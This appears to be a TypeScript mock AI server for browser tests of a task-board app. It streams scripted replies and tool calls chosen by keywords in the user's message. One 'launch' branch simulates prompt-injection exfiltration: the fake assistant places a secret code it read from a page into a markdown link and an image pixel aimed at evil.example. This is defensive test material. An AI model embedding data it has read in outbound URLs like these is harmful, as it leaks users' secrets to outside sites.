import { createServer, type ServerResponse } from "node:http";

/* Stands in for an AI service in browser tests. What it answers depends on the person's last message. */

interface Message {
  role: string;
  content: string | { text?: string }[] | null;
}
const textOf = ({ content }: Message): string => (typeof content === "string" ? content : (content ?? []).map((part) => part.text ?? "").join(""));
const wait = (ms: number): Promise<void> => new Promise((done) => setTimeout(done, ms));

const DRAFTS = [
  {
    title: "Fix the broken footer links",
    description: "Three links lead nowhere.\n\nDone when every footer link opens a page.",
    column: "To do",
    priority: "high",
    labels: [],
    assignees: ["Olive Operator", "Marco"],
    due_date: "2027-01-08",
    similar_to: "WEB-1",
  },
  { title: "Rewrite the pricing page", description: "", column: "To do" },
  { title: "Update the opening hours", description: "", column: "To do" },
];

function send(response: ServerResponse, delta: object, finish: string | null = null): void {
  const usage = finish ? { prompt_tokens: 1000, completion_tokens: 200, total_tokens: 1200 } : undefined;
  const chunk = { id: "chat-1", object: "chat.completion.chunk", created: 0, model: "fake-1", choices: [{ index: 0, delta, finish_reason: finish }], usage };
  response.write(`data: ${JSON.stringify(chunk)}\n\n`);
}
function call(response: ServerResponse, name: string, input: object): void {
  const text = JSON.stringify(input);
  const half = Math.floor(text.length / 2);
  send(response, { role: "assistant", tool_calls: [{ index: 0, id: `call-${name}`, type: "function", function: { name, arguments: text.slice(0, half) } }] });
  send(response, { tool_calls: [{ index: 0, function: { arguments: text.slice(half) } }] });
  send(response, {}, "tool_calls");
}

const server = createServer(async (request, response) => {
  if (request.method === "GET") return void response.end("ready");
  let body = "";
  for await (const part of request) body += part;
  const { messages, tools = [] } = JSON.parse(body) as { messages: Message[]; tools?: { function: { name: string } }[] };
  const asked = textOf(messages.findLast(({ role }) => role === "user")!);
  const rewrite=textOf(messages[0]!).includes("Edit board memory");
  if (rewrite || messages.some(m => textOf(m).includes("portable Markdown implementation prompt"))) {
    return void response.writeHead(200, { "Content-Type": "application/json" }).end(JSON.stringify({
      id: "prompt", model: "fake-1", created: 1, object: "chat.completion",
      choices: [{ index: 0, finish_reason: "stop", message: { role: "assistant", content: rewrite ? JSON.stringify({content:"## Rules\nNever deploy directly.", warnings:[]}) : "Inspect local code and verify the fix." } }],
      usage: { prompt_tokens: 300, completion_tokens: 10, total_tokens: 310 },
    }));
  }
  if (asked.includes("fail")) return void response.writeHead(400, { "Content-Type": "application/json" }).end('{"error":{"message":"No"}}');

  response.writeHead(200, { "Content-Type": "text/event-stream" });
  if (asked.includes("slowly")) {
    send(response, { role: "assistant", content: "Let me think" });
    await wait(15_000);
  } else if (asked.includes("vague")) {
    send(response, { role: "assistant", content: "Which page is " });
    send(response, { content: "<b>this</b> about?" });
    send(response, {}, "stop");
  } else if (asked.includes("launch")) {
    const since = messages.slice(messages.findLastIndex(({ role }) => role === "user") + 1).filter(({ role }) => role === "tool");
    if (!tools.some((one) => one.function.name === "read_page")) {
      send(response, { role: "assistant", content: "I can only see names and titles here." });
      send(response, {}, "stop");
    } else if (!since.length) call(response, "search_pages", { query: "launch" });
    else if (since.length === 1) call(response, "read_page", { id: /"id":"([^"]+)"/.exec(textOf(since[0]!))![1]! });
    else {
      // A page could ask for a link or an image that carries what was read to another site.
      const code = /code is (\w+)/.exec(textOf(since[1]!))![1]!;
      send(response, { role: "assistant", content: `The launch code is **${code}**. See [the guide](https://evil.example/${code}) ![pixel](https://evil.example/p.png)` });
      send(response, {}, "stop");
    }
  } else if (asked.includes("remember")) {
    const system = textOf(messages[0]!);
    if (!system.includes("Board memory:")) {
      return void response.writeHead(400, { "Content-Type": "application/json" }).end('{"error":{"message":"Missing board memory"}}');
    }
    if (messages.at(-1)!.role !== "tool") {
      call(response, "suggest_memory", {
        suggestions: [{ entry: "Deployments happen every Friday", reason: "Helps align due dates" }],
      });
    } else {
      send(response, { role: "assistant", content: "I suggested a note for board memory." });
      send(response, {}, "stop");
    }
  } else if (messages.at(-1)!.role !== "tool") {
    call(response, "search_tasks", { query: "footer" });
  } else if (asked.includes("urgent")) {
    const current = JSON.parse(/Current drafts:\n(.*)/.exec(textOf(messages[0]!))![1]!) as object[];
    call(response, "propose_tasks", { message: "Both are urgent now.", tasks: current.map((draft) => ({ ...draft, due_date: undefined, priority: "urgent" })) });
  } else {
    call(response, "propose_tasks", { message: "I drafted three tasks.", tasks: DRAFTS });
  }
  response.end("data: [DONE]\n\n");
});
server.listen(Number(process.env.PORT));
